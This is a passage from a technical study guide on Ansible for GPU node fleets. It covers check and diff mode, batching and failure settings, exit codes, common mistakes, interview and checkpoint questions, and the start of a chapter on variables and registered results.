A pipe can hide failures. Picture `nvidia-smi` failing with an error while `wc` succeeds on the empty output. The pipeline reports success, and the playbook believes the node has no GPUs and moves on. `set -o pipefail` only works in bash, so the probe needs `executable: /bin/bash` and `set -o pipefail;`. If that gets fragile, keep the probe simple or split it into a module call plus Jinja filters.

### 5. Check mode and diff

Before a change touches a production node, you want to know what it would do. Check mode runs the playbook without applying the changes, and diff mode shows the content differences. Together they give you a preview. The preview is only as good as the modules behind it, so this section also names the places where it falls short.

Think of check mode as a dress rehearsal. The actors walk through their marks, but the curtain stays down and the audience sees nothing. Before a playbook touches a GPU fleet, you want to see what it would change. `ansible-playbook --check` (`-C`) asks the modules to report what they would change, without changing anything. `--diff` (`-D`) adds the before and after content for files and templates. Together they act as the fleet's "terraform plan". You can run both at once:

```bash
ansible-playbook site.yml --check --diff --limit gpu001
```

The preview has limits, so read the rules below before you rely on it. A preview that looks clean can still hide a problem, and the rules explain where those problems hide.

Most core modules support check mode. `command`, `shell` and `raw` skip in check mode, though, unless they have `creates` or `removes`. You can set `check_mode: false` to run them anyway, but only do that for read-only commands. Modules that do not support check mode are skipped with a note.

Think of a dependent task as a recipe step that needs the previous step to have actually happened. In check mode, the earlier step never happens, so the later step is judging an oven that is still cold. Tasks that depend on the real effects of earlier tasks are the tricky ones. Installing a package and then configuring its file is one example. Such tasks can fail or mispredict in check mode. Mitigate them with `when: not ansible_check_mode` or `ignore_errors: "{{ ansible_check_mode }}"`, and design the playbook so that reads, such as `stat` and probes, set `check_mode: false`.

`--diff` can leak secrets. Set `diff: false` on any task that renders secrets. Treat check mode as a risk reducer, not as proof that a change is safe. Follow it with a canary application and verification.

Picture someone who logged in to a node last week and changed a setting by hand. Nothing in the playbook knows about it, and the next normal run quietly reverts the change. A scheduled dry run notices the difference before anyone is surprised by it. Scheduled `--check` runs also detect drift. A run that exits non-zero or reports `changed>0` reveals manual changes, as described in 4.2. Use the `--check --diff` output as evidence in pull requests.

You can also override the mode for a single task. `check_mode: true` forces a dry run for that task, even in a real run, which helps when you want to preview a risky step. `check_mode: false` forces execution in check mode, which suits probes.

Keep the skipped tasks in mind when you read a clean check run. A skipped task has not been previewed at all. Scan the recap for `skipped` counts before you approve a change, and if a risky task is in that skipped group, the clean result means less than it appears to.

### 6. Controlling execution

Picture a playbook that is correct on one test node and then runs on forty production nodes in a single wave. If the change breaks something subtle, every node breaks together, and the only recovery is a rebuild. A playbook that is correct on one node can still fail badly on forty nodes at once. Execution control decides which hosts run, in what order, how many at a time, and when to stop. These settings turn a risky change into a staged one, and they are the difference between a bad batch and a bad fleet.

Most runs do not need to touch the whole fleet, and most playbooks contain tasks you do not want to repeat every time. Think of these flags as the controls on a dimmer switch. They let you turn the change down to a single host, a single task, or a single step before you turn it up to the whole room. The flags below let you choose the hosts, choose the tasks, and inspect a run before it happens.

#### Targeting and iteration

```bash
ansible-playbook site.yml --limit 'gpu_h100:&rack_r01'        # slice of the fleet
ansible-playbook site.yml --tags packages,monitoring          # only tagged tasks
ansible-playbook site.yml --skip-tags slow
ansible-playbook site.yml --start-at-task "Install baseline packages"
ansible-playbook site.yml --step                               # confirm each task interactively
ansible-playbook site.yml --list-tasks --list-tags --list-hosts
ansible-playbook site.yml -e "nvidia_driver_branch=555" -e @extra.yml
ansible-playbook site.yml --syntax-check
ansible-playbook site.yml -f 50 -vv
```

The `--step` flag makes you confirm each task, and the `--list-*` flags show what a run would touch. Tags are set with `tags:` on tasks, blocks, plays, roles and imports. Two special tags behave differently. `always` runs unless you pass `--skip-tags always`, and `never` runs only when you request it. Use a small, consistent tag vocabulary such as `packages`, `config`, `services`, `firewall` and `monitoring`. Tags are a convenience, not a safety mechanism, because a tagged partial run skips dependencies and can leave nodes half-configured. Picture a `--tags config` run that rewrites a Slurm config on a node whose packages were never updated. The file is correct on paper, and the node cannot read it. Use tags to save time on a run that you already understand, not to skip the steps you have not checked.

#### Batching, strategies and failure semantics

Batches limit the damage. Think of a batch as a small test flight. If a bad change reaches two nodes out of forty, you stop there and investigate, and the other thirty-eight are still healthy. The cost of the test flight is time, and the benefit is that a mistake stays small. Failure semantics decide what happens to the other hosts when one of them fails. Learn these rules before you rely on them, because the default behaviour is not always the one you would choose during an incident.

The play below puts the batching and failure settings in one place, with a comment on each line.

```yaml
- hosts: gpu
  serial: [1, "10%", "25%"]       # first batch 1 host (canary), then 10%, then 25% for the rest
  max_fail_percentage: 5          # abort the play if >5% of a batch fails
  any_errors_fatal: true          # one failure stops all hosts (use for dangerous steps)
  strategy: linear                # default: each task completes on all batch hosts before the next
  order: shuffle
```

Walk through the play above in order. The first batch holds one host, so that node runs the whole play alone. If it passes, the next batch takes 10% of the group, and the batch after that takes 25%, until the rest of the fleet is covered. At each batch boundary, the `max_fail_percentage` rule decides whether the play continues. `serial` limits how many hosts are in play at once. It accepts integers, percentages or a list that grows, and it is the foundation of rolling upgrades and canaries. The default strategy is `linear`, where each task finishes on all batch hosts before the next task starts. `strategy: free` lets each host run ahead on its own. That is faster for independent tasks, but it is unsuitable when later tasks depend on all hosts finishing. `host_pinned` and `debug` are variations on these strategies.

Think of `strategy: free` as a line of checkout counters where each shopper moves on as soon as their own basket is done. Think of the default `strategy: linear` as a single queue where everyone finishes one step before anyone starts the next. `throttle: N` caps concurrency for one specific task, such as a package-mirror load, regardless of forks. `run_once: true` runs a task on one host in the batch. Combine it with `delegate_to` for specific delegation, and use `delegate_facts` carefully.

`delegate_to` runs a task on another host while it keeps using the current host's variables. You might call a load balancer API to drain a node, update DNS, or talk to a BMC from a bastion. `delegate_to: localhost` is the common case. Keep in mind that connection variables come from the delegated host, and `become` may differ.

Picture a firmware flash that takes most of an hour. A plain SSH session would sit idle that whole time, and a firewall could drop it before the flash finishes. `async` moves the work to a background job on the host, so the session can end without stopping the flash. `async: 3600` with `poll: 0` fires a long task in the background, and you check on it later with `async_status`. `poll: 15` waits while it polls. This helps with firmware flashes, large package installs and avoiding SSH timeouts.

Failure policy decides what happens after a host fails, and each knob answers a different question. Should the whole play stop? Should a batch stop once too many hosts fail? Should one failed task be ignored? Should handlers still run on a host that failed? `any_errors_fatal`, `max_fail_percentage`, `ignore_errors`, `ignore_unreachable` and `force_handlers` are failure policy knobs. By default, a failed host is removed from the rest of the play. Handlers do not run for failed hosts unless you set `force_handlers: true`.

Timeouts come in three forms: `timeout:` on tasks, the `timeout` setting in `ansible.cfg` for the SSH connection, and `async` for long operations. A hung command without a timeout blocks the run.

#### Exit codes and recap

Think of the recap as the end-of-shift report a supervisor reads. It lists every host and says what happened to each one. Read the recap as a scorecard. Each counter says how many tasks passed, changed, failed or were skipped on each host. The exit code is the same story in one number, which is what a CI job or a scheduler sees.

`ansible-playbook` exits with 0 on success and 1 for a generic error. Exit code 2 means one or more hosts failed, and 3 means one or more hosts were unreachable. Exit code 4 means a parse error, and 5 means bad or incomplete options. Exit code 99 means the run was interrupted, and 250 means an unexpected error.

In CI, treat any non-zero exit as a failure. For drift detection, parse the recap and look at the `changed=` counts, or use `ANSIBLE_STDOUT_CALLBACK=json` or `ansible.posix.json` for machine-readable output.

```text
PLAY RECAP
gpu001 : ok=12 changed=3 unreachable=0 failed=0 skipped=2 rescued=0 ignored=0
gpu002 : ok=12 changed=3 unreachable=0 failed=1 skipped=2 rescued=0 ignored=0   <- failure
```

In this recap, `gpu002` reports one failed task, and that line is marked. The other host finished with no failures, even though both hosts ran the same play. A single failed counter is enough to make the whole run worth investigating, so read every line, not only the first one.

### 9. Common mistakes

Playbook mistakes usually show up on the second run, not the first. The first run is usually a success, because everything is new and every task has work to do. The second run is where the hidden problems show up, as a stream of changes that should not be there. A task that reports `changed` every time, or a shell command with no guard, looks fine until someone reruns the playbook and sees the noise. Keep the second run in mind as you read this list.

Most playbook failures trace back to a short list of habits. Check each of these against your own playbooks.

- Missing task names make the log unreadable, and so do names that describe commands instead of desired state.
- Using `shell` or `command` for things a module already does is a common mistake. So is leaving out `changed_when`, which makes the recap lie. Ignoring `rc` is another.
- Using `state: latest` in routine runs causes unplanned upgrades, which arrive without a change request and without a test. Leaving driver versions unpinned has a similar effect, because the next routine run can pull in a driver that the training stack has never seen.
- Sprinkling `ignore_errors: true` through a playbook silences problems instead of handling them. Think of it as taping over a smoke alarm. The alarm still sounds in the playbook, but nobody hears it, and the recap looks green while the problem grows.
- Templates that are not idempotent, such as ones with timestamps or random values, are a common mistake. So are handler storms.
- Assuming check mode is a perfect prediction is a mistake, and so is leaking secrets through `--diff`.
- Running against `all` with no `--limit` or `serial`, and having no canary, is risky.
- Using tags as the safety mechanism and skipping prerequisite tasks.
- Using `lineinfile` with a loose regex can rewrite lines you did not intend to change. Editing files that should be fully templated or drop-ins is another.
- Not setting modes explicitly is a trap, because of YAML octal pitfalls. Quote the modes, such as `"0644"`.
- Long-running tasks without `async` or timeouts are a problem, because SSH timeouts can kill firmware updates.
- Relying on task order across plays without verifying dependencies.

### 10. Interview angles

Interviewers want to hear how you think about risk. A good answer explains idempotency, check mode and staged rollout in the same breath, and it says which one you would reach for first.

- "How do you make a playbook idempotent? What breaks idempotency?"
- "Explain check mode and its limits. How would you do a safe production change? Cover check and diff, a canary via `serial`, validation, and `max_fail_percentage`."
- "`command` vs `shell` vs `raw` vs `script`?"
- "How do you perform a rolling update across 500 nodes with a canary?"
- "What does `delegate_to` do and when do you use `run_once`?"
- "How do you handle long-running tasks and SSH timeouts? Point to async and poll."
- "What do `changed_when` and `failed_when` do?"
- "Tags: how do you use them and what are the risks?"
- "How do you know the playbook is safe to rerun? A second run should show `changed=0`, and a Molecule idempotence test can check it too."

### Checkpoint questions (20)

<details>
<summary>1. What is the exact execution order of phases within an Ansible play (`pre_tasks`, `roles`, `tasks`, `post_tasks`, and `handlers`)?</summary>

Within one play, Ansible runs the phases in a fixed sequence that you can count on:
1. Fact gathering, using `setup`, when `gather_facts: true` is set.
2. `pre_tasks`, for example asserting the OS family, checking that the node is `DRAIN`ed in Slurm, or taking the node out of a load balancer.
3. Flushing the handlers that `pre_tasks` notified.
4. `roles`, as listed under `roles:`.
5. `tasks`, as listed under `tasks:`.
6. Flushing the handlers that `roles` and `tasks` notified.
7. `post_tasks`, for example running `nvidia-smi` or `uri` smoke tests and returning the node to service.
8. Flushing the handlers that `post_tasks` notified.

If you need pending handlers to run right before a phase ends, put `meta: flush_handlers` inside that phase.
</details>

<details>
<summary>2. How does Handler deduplication and ordering work when multiple tasks notify the same handler (*Ansible: Up and Running*, Chapter 3)?</summary>

A handler runs only when the task that notifies it reports `changed: true`. In `webservers-tls.yml`, four tasks notify `Restart nginx`: `Copy TLS files`, `Manage nginx config template`, `Enable configuration` and `Install home page`. If all four report `changed` and all specify `notify: Restart nginx`, Ansible deduplicates the notifications. It then runs `Restart nginx` only once, at the end of the phase. When several different handlers are notified, they run in the order they appear in the `handlers:` section, not in the order the tasks notified them. By default, a host that fails a later task in the play has its pending handlers skipped, unless `force_handlers: true` is set.
</details>

<details>
<summary>3. What makes a task idempotent, and why does putting `{{ ansible_date_time.iso8601 }}` inside a template break idempotency?</summary>

A task is idempotent when a second run against a host that is already in the desired state makes zero changes. It reports `ok` and `changed=0`. A template that embeds a dynamic timestamp (`{{ ansible_date_time.iso8601 }}`) or a random value breaks this. If you run the playbook again, the rendered file differs on every single run. As a result, `template` overwrites the file and reports `changed=1` on every run. That ruins `--check` drift detection, and it can trigger service-restart handler storms across the fleet on every run.
</details>

<details>
<summary>4. Why should GPU node playbooks use `state: present` with pinned versions and `dpkg_selections` (`hold`) instead of `state: latest`?</summary>

`state: latest` on `package` or `apt` upgrades a package whenever the upstream repositories publish a new version. A routine configuration playbook can therefore unexpectedly upgrade the Linux kernel or the NVIDIA driver (`nvidia-driver-550`) on a subset of nodes. That breaks kernel-module ABI matching across a multi-node training job. Always use `state: present` with pinned version strings, such as `nvidia-driver-550=550.90.07-1`. Lock critical packages with `ansible.builtin.dpkg_selections`, using `selection: hold`, or with `yum versionlock` on RHEL.
</details>

<details>
<summary>5. In *Ansible: Up and Running*, Chapter 3's `webservers-tls.yml`, how does `ansible.builtin.file` create directories and symlinks, and where do `copy` and `template` look for source files?</summary>

- `ansible.builtin.file` with `state: directory` (`path: /etc/nginx/ssl/`, `mode: '0750'`) creates the directory tree, like `mkdir -p`. With `state: link` (`src: /etc/nginx/sites-available/default`, `dest: /etc/nginx/sites-enabled/default`), it creates a symbolic link, like `ln -s`. With `state: absent`, it removes a file, a symlink or a directory tree.
- For relative `src:` paths, `ansible.builtin.copy` searches the `files/` subdirectory next to the playbook or role. `ansible.builtin.template` searches the `templates/` subdirectory instead.
</details>

<details>
<summary>6. Compare `lineinfile`, `blockinfile`, `assemble`, and `template`—when should you avoid `lineinfile`?</summary>

- `template`: Use it whenever you own the whole file or a `.d/` drop-in. It renders the complete file deterministically from Git, so no unmanaged lines can linger (`WISB == WIRI`).
- `blockinfile`: This inserts or updates a multi-line block between the `# BEGIN ANSIBLE MANAGED BLOCK` and `# END ANSIBLE MANAGED BLOCK` markers in a shared file.
- `lineinfile`: This makes sure a single line that matches `regexp:` is present or absent. Avoid it on complex structured configs, and where a drop-in directory such as `/etc/ssh/sshd_config.d/` or `/etc/sysctl.d/` exists. A loose `regexp` can accidentally rewrite the wrong line or append duplicate entries.
- `assemble`: This concatenates several fragment files from a directory into one target file.
</details>

<details>
<summary>7. How does `ansible.posix.sysctl` manage kernel parameters idempotently?</summary>

`ansible.posix.sysctl` reads the live value under `/proc/sys/`, and it also checks the target `sysctl_file`. With `name: vm.swappiness`, `value: "1"`, `sysctl_file: /etc/sysctl.d/90-ai.conf`, `state: present` and `reload: true`, it changes something only if either value differs. When that happens, it updates `/etc/sysctl.d/90-ai.conf` and runs `sysctl -p /etc/sysctl.d/90-ai.conf` to apply the setting in memory.
</details>

<details>
<summary>8. How do you make `command` and `shell` tasks idempotent and safe using `creates`, `removes`, `changed_when`, `failed_when`, and `pipefail`?</summary>

1. `args: { creates: /path/to/file }` skips the command if `/path/to/file` already exists on the target. `removes:` works the other way. It skips the command if the path does *not* exist.
2. `changed_when:` overrides when the task reports `CHANGED`. For read-only probes, such as `dcgmi profile --status` and `scontrol show node`, set `changed_when: false`. For state-toggling commands, such as `nvidia-smi -i 0 -mig 1`, evaluate stdout instead: `changed_when: "'Enabled' in mig_set.stdout"`.
3. `failed_when:` overrides how failure is detected, for example `failed_when: prof.rc != 0 and 'not supported' not in prof.stderr`.
4. Shell pipes need care. In `/bin/sh`, `cmd1 | cmd2` returns only the exit code of `cmd2`, which hides failures in `cmd1`. Set `args: { executable: /bin/bash }` and start the command with `set -o pipefail;`. Always sanitize variables too, with `{{ var | quote }}`.
</details>

<details>
<summary>9. How do `--check`, `--diff`, and the per-task `check_mode:` keyword interact?</summary>

When you run `ansible-playbook site.yml --check --diff`, declarative modules such as `package`, `file`, `template`, `service` and `sysctl` simulate their work. They print unified before and after file diffs through `--diff`.

The `command`, `shell` and `raw` tasks are skipped in `--check` mode. The exception is a task that specifies `creates:` or `removes:`, or that sets `check_mode: false`.

So a read-only inspection task, such as `command: scontrol show node ...` or `stat`, must set `check_mode: false` and `changed_when: false` when later `when:` conditions in a `--check` run need its registered output. Then the task executes during `--check`. Setting `check_mode: true` on a task does the reverse. It forces that one task to run in dry-run mode, even during a real playbook run.
</details>

<details>
<summary>10. How do `until`, `retries`, and `delay` work on a task waiting for a service or daemon to converge?</summary>

```yaml
- name: Wait for DCGM exporter metrics endpoint
  ansible.builtin.uri:
    url: http://127.0.0.1:9400/metrics
  register: dcgm_http
  retries: 6
  delay: 5
  until: dcgm_http.status == 200
```

Ansible runs the module and stores the result in `dcgm_http`. It then evaluates the `until:` Jinja2 expression. If the expression is `False`, Ansible waits `delay` seconds, which is `5`s here, and tries again. It retries up to `retries` times, which means `6` attempts, before it marks the task as failed.
</details>

<details>
<summary>11. How do Tags (`--tags`, `--skip-tags`, `always`, `never`) work, and why are tags NOT a safety boundary?</summary>

Attaching `tags: [packages, monitoring]` to a task, role or block lets you run only the matching tasks, with `--tags monitoring`. You can also skip them, with `--skip-tags slow`.

- `always` tag: A task tagged `tags: [always]` runs on every invocation, whatever `--tags` you pass. You can exclude it explicitly with `--skip-tags always`. This suits pre-flight assertions or setting critical facts.
- `never` tag: A task tagged `tags: [never, debug_dump]` is skipped on normal runs. It runs only when you request it, with `--tags debug_dump` or `--tags never`.

Tags are not a safety boundary. Running `--tags config` skips prerequisite `packages` or `pre_tasks` drain checks, unless those checks are tagged `always`. The config can then reach an undrained node, or a node that is missing the binary.
</details>

<details>
<summary>12. How does progressive batching with `serial: [1, "10%", "100%"]` and `max_fail_percentage: 5` work?</summary>

When a play sets `serial: [1, "10%", "100%"]` and `max_fail_percentage: 5`, the batches run in order.

1. Batch 1 is the canary. Ansible runs the entire play (`pre_tasks` -> `roles` -> `tasks` -> `handlers` -> `post_tasks`) on 1 host first. If that host fails, the failure rate is $100\% > 5\%$, so Ansible aborts the entire play before it touches any other host.
2. Batch 2 is the next 10% of the group. If the canary succeeds, Ansible runs the entire play on that batch. If more than 5% of that batch fails, the play aborts.
3. Batch 3 covers the remaining hosts in batches of 100%. If the last list entry is `"25%"`, Ansible runs repeating 25% batches until all hosts finish. Inside the play, `ansible_play_batch` lists the hosts active in the current batch.
</details>

<details>
<summary>13. Compare `any_errors_fatal: true`, `max_fail_percentage`, `ignore_errors: true`, and `ignore_unreachable: true`.</summary>

- Default behavior: When a task fails on `gpu002`, `gpu002` is dropped from the rest of the play. All other hosts keep running.
- `any_errors_fatal: true`: If any single host fails any task, Ansible aborts the play across all hosts, right after the current task finishes.
- `max_fail_percentage: N`: This aborts the play if more than `N%` of the hosts in the current `serial` batch fail.
- `ignore_errors: true`: The failure is marked `ignored=1`, and later tasks keep running on that same host. Use `block`/`rescue` or a specific `failed_when` instead of blanket `ignore_errors`.
- `ignore_unreachable: true`: The play keeps running tasks even if the SSH connection to the host timed out.
</details>

<details>
<summary>14. Contrast `strategy: linear`, `strategy: free`, `strategy: host_pinned`, and the task-level `throttle` keyword.</summary>

- `strategy: linear` (default): Execution runs in lockstep. Every host in the batch must finish Task 1 before any host starts Task 2.
- `strategy: free`: Each host races through the task list without waiting for slower hosts on earlier tasks. This is faster when one host has a slow disk or network. It is unsafe if Task 3 depends on Task 2 finishing on all nodes.
- `strategy: host_pinned`: This works like `free`. Once a worker fork starts a host, it stays pinned to that host until the host finishes the entire play.
- `throttle: 5`, used as a task or block keyword: This caps concurrency for that task at `5` hosts at a time, even when the global `forks = 50` setting allows more. It stops 50 GPU nodes from saturating an internal artifact server or license server during a heavy download task.
</details>

<details>
<summary>15. How do `delegate_to` and `run_once: true` work together, and how does `delegate_to` resolve variables vs. connection settings?</summary>

- `delegate_to: <target_host>` runs the task on `<target_host>`. Examples are `delegate_to: localhost`, or `delegate_to: "{{ groups['slurm_controller'][0] }}"` to run `scontrol show node {{ inventory_hostname }}`. Jinja2 variables such as `{{ inventory_hostname }}` and `{{ ansible_host }}` are still evaluated from the point of view of the original loop host. Connection settings, however, such as `ansible_host`, `ansible_user` and `become`, apply to the delegated host.
- `run_once: true` runs the task once per batch, on the first host in the batch or on the `delegate_to` target, instead of once per host in the group. This suits database schema migrations or cluster-wide API calls. Pair it with `delegate_facts: true` if facts should attach to the delegated host.
</details>

<details>
<summary>16. How do `async` and `poll` work in a playbook task, and how do you check on a fire-and-forget (`poll: 0`) task later?</summary>

- Polling mode, with `async: 3600` and `poll: 15`: The task launches in a background daemon on the target host, with a 1-hour maximum runtime. Ansible reconnects over SSH every 15 seconds to check completion. This prevents firewall or SSH `ServerAliveInterval` idle disconnects during long driver builds or firmware flashes.
- Fire-and-forget mode, with `async: 3600` and `poll: 0`: Ansible starts the background job, registers the job handle as `register: fw_job`, and moves on to the next task without waiting. Later in the play, wait for completion with `ansible.builtin.async_status`:
  `async_status: { jid: "{{ fw_job.ansible_job_id }}" }` with `register: job_res`, `until: job_res.finished`, `retries: 120`, `delay: 10`.
</details>

<details>
<summary>17. What are the standard `ansible-playbook` POSIX exit codes (`0`, `1`, `2`, `3`, `4`, `5`, `99`, `250`)?</summary>

- `0`: All hosts succeeded (`failed=0` and `unreachable=0`).
- `1`: A generic or fatal error.
- `2`: One or more hosts had failed tasks (`failed > 0`).
- `3`: One or more hosts were unreachable (`unreachable > 0`).
- `4`: A parser or syntax error in the playbook or inventory.
- `5`: Bad or incomplete CLI options.
- `99`: The user interrupted the run (`Ctrl-C` / `SIGINT`).
- `250`: An unexpected internal exception.
</details>

<details>
<summary>18. How do `--start-at-task` and `--step` help during interactive playbook development and recovery?</summary>

- `--start-at-task "Install nvidia-persistenced unit override"`: This skips all earlier tasks and begins execution at the named task.
- `--step`: This prompts you before every task with `Perform task: ... (N)o/(y)es/(c)ontinue:`. An operator can step through a new playbook task by task on a test node, and type `c` once confident.
</details>

<details>
<summary>19. How do `ansible.builtin.get_url` (`checksum:`) and `ansible.builtin.uri` improve security and verification in playbooks (*Ansible: Up and Running*, Chapter 3)?</summary>

- `get_url` with `checksum: "sha256:{{ tool_sha256 }}"`: Before downloading, `get_url` checks whether the destination file already exists with that exact SHA-256 digest. If it does, the download is skipped, so the task stays idempotent. After downloading, it verifies the SHA-256 digest before it moves the file into place. That protects you from corrupted downloads and tampered upstream binaries.
- `uri` with `return_content: true`: This makes native HTTP and HTTPS REST API calls and health checks, such as `status_code: 200` and `failed_when: "'Running on ' not in this.content"`, without shelling out to `curl`.
</details>

<details>
<summary>20. What `ansible-lint` rules catch the most common playbook bugs in CI?</summary>

1. `fqcn[action-core]` enforces fully qualified module names, such as `ansible.builtin.copy` instead of `copy`.
2. `name[missing]` and `name[casing]` require descriptive task names on every task.
3. `command-instead-of-module` flags `command` or `shell` calls that run `apt`, `systemctl`, `git`, `mkdir`, `chmod`, `curl` or `rsync` when a native module exists.
4. `no-changed-when` flags `command` or `shell` tasks that lack `creates:`, `removes:` or `changed_when:`.
5. `risky-file-permissions` flags `copy`, `template` or `file` tasks that omit an explicit `mode:`. Without one, the mode depends on the target's ambient `umask`.
6. `risky-shell-pipe` flags `shell` tasks that use `|` without `set -o pipefail`.
</details>

## 4.7 Ansible variables, facts, templates and filters

### 1. Defining variables

A GPU fleet needs the same NCCL setting on every node, but two clusters need different values for it. NCCL is the communication library that moves data between GPUs during training, and its debug level is a setting people change often while they chase a slow job. Variables let one template or role carry both answers.

Imagine it is late on a Tuesday. A training job on the second cluster is slow, so you raise the NCCL debug level to get more detail in the logs. The next morning you find that the first cluster is printing the same verbose logs, and its disk is filling up. Nobody meant to change the first cluster. The setting was written in a place that reached further than you thought. The question this section answers is where a variable should be defined, so that the right value wins in the right place and nobody has to hunt for it later.

#### Where and how

Suppose one group of GPU nodes must stay on driver branch 550, while a single special node needs something different. A driver branch is the release line of the NVIDIA driver, so the value 550 means the 550 series. Ansible lets you set that value in several places, and the place you choose decides how far the value reaches. It helps to think of a note on your own desk, a note on the team whiteboard and a notice on the front door of the building. Each one is seen by a wider crowd. The simplest place is the play itself. A play is one block in a playbook that maps a group of hosts to a list of tasks.

```yaml
- hosts: gpu
  vars:                              # play-level
    nvidia_driver_branch: 550
    nccl_env:
      debug: WARN
      ib_hca: "mlx5_0,mlx5_1"
  vars_files:
    - vars/common.yml
    - "vars/{{ ansible_facts['os_family'] | lower }}.yml"    # OS-specific variables chosen at runtime
  vars_prompt:                        # interactive; avoid in automation
    - name: reason
      prompt: "Maintenance reason"
      private: false
  tasks:
    - name: Use a variable
      ansible.builtin.debug:
        msg: "Driver branch {{ nvidia_driver_branch }}"
      vars:                           # task-level
        extra: 1
```

Read the example from the top down. The play-level `vars` block sets two values for every host in the `gpu` group. The `vars_files` list then loads two files, and the second file name is built at run time from the operating system family that each host reports. A Debian host and a RedHat host therefore load different files, and no `if` statement is needed to make that choice. Play-level `vars` belong to the play where they are defined, so they stop applying when the play ends. `vars_files` loads its files from the list, and `vars_prompt` asks the user for a value at run time. Be careful with `vars_prompt`. It stops the run and waits for a person to type an answer, so a job that runs on a schedule or inside a pipeline has nobody there to answer it. Notice that the `vars_files` path is itself a template. It can use a fact such as `ansible_facts['os_family']`, and that is what makes the file choice automatic. The `vars:` block inside the last task lives only for that one task, so `extra` disappears as soon as the task ends.

The play is only one of several places a variable can come from. The same kind of value can be set in inventory variables and in `group_vars` or `host_vars` (4.5), and in role `defaults/` and `vars/` (4.11). On the command line, `-e` (or `--extra-vars`) accepts `key=value`, a JSON-style string such as `'{"k": [1,2]}'`, or `@file.yml`. Tasks can also create variables with `set_fact` and `register`. `include_vars` loads a file or directory into the host's variables while the run is in progress. Finally, `lookup` results and environment variables read with `lookup('env', ...)` can fill in values.

In practice, put a value where the people who own it will look for it. A cluster-wide default belongs in `group_vars/all`. A rack's special case belongs in the group for that rack. A one-off test belongs on the command line, where it vanishes when the run ends. These places are not equal. Section 1 of 4.5 explains which one wins when two of them disagree, and that is the question to ask before you rely on any value.

#### Naming and types

A variable name can contain letters, digits and underscores, but it cannot start with a digit. Avoid Python keywords and the names Ansible reserves for itself, such as `environment`, `name`, `hosts`, `tasks`, `connection` and `port`. A name like `port` looks harmless in one role, but it collides with a connection setting somewhere else. Variable names are not scoped by role, so start each name with the role or component that owns it, such as `slurm_` or `nvidia_`. The prefix tells the next reader who owns the value, and it keeps two roles from overwriting each other's `port` or `version`.

Types come from YAML, so a value can be a string, an int, a float, a boolean, a list or a dict. Quoting decides which one you get. In `nvidia_driver_branch: 550` the value is an int, but `"550.90.07"` must be quoted to stay a string. Quoting rules are covered in 4.4, and values such as `ansible_check_mode` and similar are booleans. A version such as `550.90.07` is not a number at all, because it has two dots. Quoting it keeps it as text, so a comparison on it does what you expect. When you are unsure, quote the value.

You read a value with `{{ nccl_env.debug }}`, `{{ nccl_env['ib_hca'] }}` or `{{ list[0] }}`. Use brackets when a key contains hyphens, spaces or dots, or when the key collides with a built-in Python dictionary method such as `items`, `keys`, `values`, `copy`, `get` or `update`. *Ansible: Up and Running* (chapter 5) points out the trap. If a dictionary has a key named `"values"`, writing `my_dict.values` returns Python's bound method `<built-in method values of dict object>` instead of the key's value. Subscript notation, `my_dict['values']`, always looks up the key. The rule is easy to remember with two plain examples. A key named `items` gives you a method under dot notation, and a key named `eth0.100` is a syntax error under dot notation. Brackets handle both.

The `stat` example in the same chapter (example 5-6) shows that four forms all work: `result['stat']['mode']`, `result['stat'].mode`, `result.stat['mode']` and `result.stat.mode`. Pick the form your team reads most easily, and keep it the same across one playbook. You can also join strings inside one `{{ ... }}` expression with the tilde operator `~`, as in `msg: "{{ 'The URL is https://' ~ server_name ~ '/index.html' }}"`.

Give every optional value a default, or check it with an assertion. Think of a default as a spare part kept in the drawer. `{{ optional_var | default('x') }}` supplies it only when the primary value is missing. `{{ must_exist | mandatory }}` is the opposite. It stops the job before any node is touched, which is much cheaper than discovering halfway through a fleet run that a rack variable was empty. An `assert` at the top of a play or role, such as `that: [ rack is defined, gpu_count | int > 0 ]`, fails early and with a clear message. Roles should go further and validate their inputs with an argument spec in `meta/argument_specs.yml` (4.11).

Convert types with filters such as `| int`, `| float`, `| bool`, `| string` and `| list`. A boolean written as a string, such as `"yes"` or `"True"`, needs `| bool` before you test it. Never compare a boolean with a string. The reason is that the string `"no"` is not empty, so a plain `if` test on it is true. The `| bool` filter turns the word into a real boolean first, so the test reads the way it looks.

#### Scope and lifetime

Scope answers the question "where can I read this value?", and lifetime answers "for how long?". Play and task `vars` are scoped to the place where they are defined. Inventory, group and host variables apply to each host for the whole run. `set_fact` and `register` create host-scoped variables that stay in place for the rest of the play run. With `cacheable: true` and fact caching enabled, they can also carry over into later runs.

`set_fact` has the precedence of a task-level fact, and registered variables behave in a similar way. Each one is set per host. A task with `run_once` sets the variable only on the host that ran it, unless you distribute it with `delegate_facts` or by iterating over `hostvars`. `include_vars` loads variables at runtime, and its precedence is above play vars. `vars_files` loads at the start of the play.

Here is a concrete case. A first task runs `set_fact` to store a driver value on each GPU host, and the next task in the same play reads that value. The later task sees it, because the value stays with the host for the rest of the play. A task on a different host sees its own value, not this one. If you wanted one answer shared by every host, `run_once` alone is not enough, and you need the delegation or `hostvars` route described above.

Role variables are not scoped by default, so a variable set in one role is visible to later roles and tasks. That is the reason for prefixes. Values are also rendered lazily. Lazy means "evaluated when used, not when defined". A variable defined in terms of another, such as `b: "{{ a }}-x"`, is templated at the point of use. Suppose `group_vars/all.yml` sets `driver_pkg: "nvidia-driver-{{ nvidia_driver_branch }}"`. The branch is filled in only when a task reads `driver_pkg`, so a host-level override of the branch still changes the package name that host installs. The same laziness can create recursion, and `x: "{{ x }}"` produces an error, because the value keeps asking for itself.

Before you rely on a value, check the precedence order in 4.5, because the most surprising results come from layers you did not expect.

### 2. Registered results and set_fact

A task checks whether a driver is loaded, and the next task must decide what to do based on that answer. A human would do this without thinking. You run a command, read its output, and then choose your next step. An automation play needs the same loop, and `register` and `set_fact` are how the play keeps the answer. `register` stores the output of a task in a variable. `set_fact` turns a value you computed into a variable that the rest of the play can read. Together they let one task's result shape the work that follows.

A later task often needs a value that an earlier command printed, such as the driver version. You capture that output with `register`, then clean it up with `set_fact`. The example below shows both steps. Read it as a short story. First, Ansible runs `nvidia-smi` on the host and keeps everything the command printed. Second, `set_fact` takes the first line of that output and trims the spaces around it. Third, the `debug` task shows you the raw structure, so you can see each piece yourself before you rely on it.

```yaml
- name: Query driver version
  ansible.builtin.command: nvidia-smi --query-gpu=driver_version --format=csv,noheader
  register: drv
  changed_when: false

- name: Keep a clean value
  ansible.builtin.set_fact:
    current_driver: "{{ drv.stdout_lines[0] | trim }}"

- ansible.builtin.debug:
    var: drv                             # show the whole structure: rc, stdout, stdout_lines, stderr, changed, failed, start, end, delta, cmd
```

